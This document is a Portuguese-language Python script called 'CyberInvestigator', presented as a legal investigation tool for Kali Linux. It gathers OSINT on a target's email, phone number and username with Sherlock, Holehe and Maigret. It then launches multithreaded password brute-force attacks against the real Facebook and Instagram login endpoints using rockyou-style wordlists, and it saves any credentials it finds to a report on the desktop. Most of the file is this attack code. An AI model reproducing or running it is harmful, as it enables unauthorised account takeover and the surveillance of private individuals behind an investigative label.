#!/usr/bin/env python3
"""
CyberInvestigator - Versão Kali Linux Exclusiva
Ferramenta Completa de Investigação Criminal
"""

import os
import sys
import time
import subprocess
import requests
import threading
from concurrent.futures import ThreadPoolExecutor
import json
import random
from datetime import datetime

class KaliInvestigator:
    def __init__(self):
        self.version = "Kali-4.0"
        self.found_data = []
        self.session = requests.Session()
        self.desktop_path = os.path.expanduser("~/Desktop")
        self.report_file = os.path.join(self.desktop_path, "relatorio_investigacao.txt")
        
    def banner(self):
        print(f"""
    ╔══════════════════════════════════════════════════════╗
    ║               C Y B E R I N V E S T I G A T O R      ║
    ║               VERSÃO KALI LINUX EXCLUSIVA            ║
    ║                   Versão {self.version}              ║
    ║         USO EXCLUSIVO PARA INVESTIGAÇÕES LEGAIS      ║
    ╚══════════════════════════════════════════════════════╝
        """)

    def install_kali_dependencies(self):
        """Instala TODAS as dependências no Kali Linux"""
        print("\n🔧 INSTALANDO DEPENDÊNCIAS DO KALI LINUX...")
        
        # Atualiza sistema
        print("🔄 Atualizando repositórios...")
        subprocess.run(["sudo", "apt", "update"], capture_output=True)
        
        # Instala pacotes Python
        pip_packages = [
            "requests", "bs4", "colorama", "lxml", "urllib3",
            "beautifulsoup4", "python-nmap", "scapy", "pillow"
        ]
        
        for package in pip_packages:
            print(f"📦 Instalando {package}...")
            result = subprocess.run([
                "sudo", "pip3", "install", package
            ], capture_output=True, text=True)
            if result.returncode == 0:
                print(f"✅ {package} instalado")
            else:
                print(f"⚠️  Erro em {package}: {result.stderr}")
        
        # Instala ferramentas OSINT
        print("\n🔍 INSTALANDO FERRAMENTAS OSINT...")
        
        osint_tools = [
            "git clone https://github.com/sherlock-project/sherlock.git",
            "pip3 install holehe",
            "pip3 install maigret",
            "pip3 install social-analyzer",
            "sudo apt install -y whatweb nikto dirb gobuster"
        ]
        
        for tool in osint_tools:
            try:
                if "git clone" in tool:
                    tool_name = tool.split("/")[-1].replace(".git", "")
                    if not os.path.exists(tool_name):
                        subprocess.run(tool.split(), capture_output=True)
                        print(f"✅ {tool_name} instalado")
                else:
                    subprocess.run(tool.split(), shell=True, capture_output=True)
                    print(f"✅ {tool} executado")
            except Exception as e:
                print(f"⚠️  Erro em {tool}: {e}")
        
        print("✅ TODAS as dependências foram instaladas!")

    def start_burp_suite(self):
        """Inicia Burp Suite no Kali"""
        print("\n🔧 INICIANDO BURP SUITE...")
        try:
            subprocess.Popen(["burpsuite"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            print("✅ Burp Suite iniciado em background")
            time.sleep(3)
        except:
            print("❌ Burp Suite não encontrado. Instale com: sudo apt install burpsuite")

    def get_investigation_info(self):
        """Obtém informações da investigação"""
        print("\n" + "="*60)
        print("📋 CONFIGURAÇÃO DA INVESTIGAÇÃO")
        print("="*60)
        
        target_email = input("📧 Email alvo: ").strip()
        target_phone = input("📱 Telefone alvo: ").strip()
        target_username = input("👤 Username alvo: ").strip()
        
        print("\n📁 CONFIGURAÇÃO DE WORDLISTS:")
        user_list = input("Caminho para wordlist de usuários: ").strip() or "/usr/share/wordlists/metasploit/unix_users.txt"
        pass_list = input("Caminho para wordlist de senhas: ").strip() or "/usr/share/wordlists/rockyou.txt"
        
        print("\n🎯 SERVIÇOS PARA INVESTIGAÇÃO:")
        print("1. Facebook    2. Instagram   3. Gmail")
        print("4. Twitter     5. WhatsApp    6. Todos")
        service_choice = input("Escolha (ex: 1,2,3 ou 'todos'): ").strip() or "todos"
        
        services_map = {
            '1': 'facebook', '2': 'instagram', '3': 'gmail',
            '4': 'twitter', '5': 'whatsapp'
        }
        
        if service_choice.lower() == 'todos' or service_choice == '6':
            target_services = ['facebook', 'instagram', 'gmail', 'twitter', 'whatsapp']
        else:
            target_services = [services_map.get(s.strip()) for s in service_choice.split(',') if services_map.get(s.strip())]
        
        return {
            'email': target_email,
            'phone': target_phone,
            'username': target_username,
            'user_list': user_list,
            'pass_list': pass_list,
            'services': target_services,
            'threads': 20
        }

    def run_osint_investigation(self, config):
        """Executa investigação OSINT completa"""
        print("\n" + "="*60)
        print("🌐 INICIANDO VARREDURA OSINT COMPLETA")
        print("="*60)
        
        # Sherlock - Redes Sociais
        if config['username']:
            print("\n🔍 EXECUTANDO SHERLOCK...")
            try:
                subprocess.run([
                    "python3", "sherlock/sherlock.py",
                    "--verbose", "--csv", "--print-found",
                    config['username']
                ], timeout=300)
            except Exception as e:
                print(f"⚠️  Sherlock: {e}")

        # Holehe - Verificação de Email
        if config['email']:
            print("\n📧 EXECUTANDO HOLEHE...")
            try:
                result = subprocess.run([
                    "holehe", config['email']
                ], capture_output=True, text=True, timeout=180)
                if result.stdout:
                    for line in result.stdout.split('\n'):
                        if config['email'] in line:
                            self.found_data.append(f"HOLEHE: {line}")
                            print(f"   🔍 {line}")
            except Exception as e:
                print(f"⚠️  Holehe: {e}")

        # Maigret - Análise Avançada
        if config['username']:
            print("\n🕵️ EXECUTANDO MAIGRET...")
            try:
                subprocess.run([
                    "maigret", config['username'],
                    "--timeout", "10",
                    "--print-found"
                ], timeout=300)
            except Exception as e:
                print(f"⚠️  Maigret: {e}")

    def facebook_attack(self, username, password):
        """Ataque ao Facebook"""
        try:
            response = self.session.post(
                'https://facebook.com/login.php',
                data={'email': username, 'pass': password},
                timeout=10,
                allow_redirects=False
            )
            if response.status_code == 302:
                return True, f"FACEBOOK: {username}:{password}"
        except:
            pass
        return False, ""

    def instagram_attack(self, username, password):
        """Ataque ao Instagram"""
        try:
            response = self.session.post(
                'https://instagram.com/accounts/login/ajax/',
                data={'username': username, 'password': password},
                headers={'X-Requested-With': 'XMLHttpRequest'},
                timeout=10
            )
            if response.status_code == 200 and '"authenticated":true' in response.text:
                return True, f"INSTAGRAM: {username}:{password}"
        except:
            pass
        return False, ""

    def run_bruteforce_attack(self, config):
        """Executa ataques de brute force"""
        print("\n" + "="*60)
        print("💥 INICIANDO BRUTE FORCE AVANÇADO")
        print("="*60)
        
        # Carrega wordlists padrão do Kali se não especificadas
        user_list = config['user_list']
        pass_list = config['pass_list']
        
        # Tenta wordlists padrão do Kali se as especificadas não existirem
        if not os.path.exists(user_list):
            kali_users = [
                "/usr/share/wordlists/metasploit/unix_users.txt",
                "/usr/share/wordlists/seclists/Usernames/top_shortlist.txt"
            ]
            for kali_user in kali_users:
                if os.path.exists(kali_user):
                    user_list = kali_user
                    break
        
        if not os.path.exists(pass_list):
            kali_passwords = [
                "/usr/share/wordlists/rockyou.txt",
                "/usr/share/wordlists/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt"
            ]
            for kali_pass in kali_passwords:
                if os.path.exists(kali_pass):
                    pass_list = kali_pass
                    break
        
        print(f"📁 Usuários: {user_list}")
        print(f"🔑 Senhas: {pass_list}")
        
        # Carrega wordlists
        try:
            with open(user_list, 'r', encoding='utf-8', errors='ignore') as f:
                users = [line.strip() for line in f if line.strip()][:100]  # Limita para teste
        except:
            users = [config['username'], config['email']]
            
        try:
            with open(pass_list, 'r', encoding='utf-8', errors='ignore') as f:
                passwords = [line.strip() for line in f if line.strip()][:500]  # Limita para teste
        except:
            passwords = ["123456", "password", "123456789", "12345678", "12345"]
        
        # Executa ataques
        for service in config['services']:
            print(f"\n🎯 ATACANDO {service.upper()}...")
            
            targets = []
            if config['username']: targets.append(config['username'])
            if config['email']: targets.append(config['email'])
            
            for target in targets:
                if service == 'facebook':
                    attack_func = self.facebook_attack
                elif service == 'instagram':
                    attack_func = self.instagram_attack
                else:
                    continue
                
                with ThreadPoolExecutor(max_workers=config['threads']) as executor:
                    futures = [executor.submit(attack_func, target, pwd) for pwd in passwords]
                    
                    for i, future in enumerate(futures):
                        try:
                            success, result = future.result(timeout=10)
                            if success:
                                print(f"🎉 CREDENCIAL ENCONTRADA: {result}")
                                self.found_data.append(result)
                        except:
                            pass

    def generate_desktop_report(self, config):
        """Gera relatório completo no Desktop"""
        print("\n" + "="*60)
        print("📊 GERANDO RELATÓRIO NO DESKTOP")
        print("="*60)
        
        with open(self.report_file, 'w', encoding='utf-8') as f:
            f.write("RELATÓRIO DE INVESTIGAÇÃO - CYBERINVESTIGATOR\n")
            f.write("="*50 + "\n")
            f.write(f"Data: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Sistema: Kali Linux\n")
            f.write(f"Versão: {self.version}\n\n")
            
            f.write("INFORMAÇÕES DO ALVO:\n")
            f.write("-" * 30 + "\n")
            f.write(f"Email: {config['email']}\n")
            f.write(f"Telefone: {config['phone']}\n")
            f.write(f"Username: {config['username']}\n\n")
            
            f.write("SERVIÇOS INVESTIGADOS:\n")
            f.write("-" * 30 + "\n")
            for service in config['services']:
                f.write(f"• {service}\n")
            f.write("\n")
            
            f.write("CREDENCIAIS E INFORMAÇÕES ENCONTRADAS:\n")
            f.write("=" * 50 + "\n")
            if self.found_data:
                for item in self.found_data:
                    f.write(f"✓ {item}\n")
            else:
                f.write("Nenhuma credencial encontrada nesta execução.\n")
            f.write("\n")
            
            f.write("RECOMENDAÇÕES:\n")
            f.write("-" * 30 + "\n")
            f.write("• Verificar arquivos gerados pelo Sherlock e Maigret\n")
            f.write("• Analisar resultados do Holehe\n")
            f.write("• Realizar investigação mais aprofundada\n")
            f.write("• Consultar logs das ferramentas\n")
        
        print(f"✅ RELATÓRIO SALVO EM: {self.report_file}")
        print("📁 O arquivo está na sua Área de Trabalho!")

    def run_complete_investigation(self):
        """Executa investigação completa"""
        self.banner()
        
        # Instala dependências
        self.install_kali_dependencies()
        
        # Inicia Burp Suite
        self.start_burp_suite()
        
        # Obtém informações
        config = self.get_investigation_info()
        
        # Confirmação
        print(f"\n🎯 RESUMO DA INVESTIGAÇÃO:")
        print(f"• Email: {config['email']}")
        print(f"• Telefone: {config['phone']}")
        print(f"• Username: {config['username']}")
        print(f"• Serviços: {', '.join(config['services'])}")
        
        input("\n🚀 Pressione ENTER para iniciar investigação completa...")
        
        # Executa OSINT
        self.run_osint_investigation(config)
        
        # Executa Brute Force
        self.run_bruteforce_attack(config)
        
        # Gera relatório
        self.generate_desktop_report(config)
        
        print(f"\n🎉 INVESTIGAÇÃO CONCLUÍDA!")
        print(f"📁 Relatório salvo em: {self.report_file}")
        print(f"🔍 Verifique também os arquivos gerados pelas ferramentas OSINT")

def main():
    try:
        investigator = KaliInvestigator()
        investigator.run_complete_investigation()
    except KeyboardInterrupt:
        print("\n❌ Investigação interrompida")
    except Exception as e:
        print(f"\n❌ Erro: {e}")

if __name__ == "__main__":
    # Verifica se está no Kali Linux
    if os.path.exists("/etc/os-release"):
        with open("/etc/os-release", "r") as f:
            if "kali" in f.read().lower():
                main()
            else:
                print("❌ Esta ferramenta é exclusiva para Kali Linux!")
    else:
        print("❌ Sistema não identificado. Execute apenas no Kali Linux!")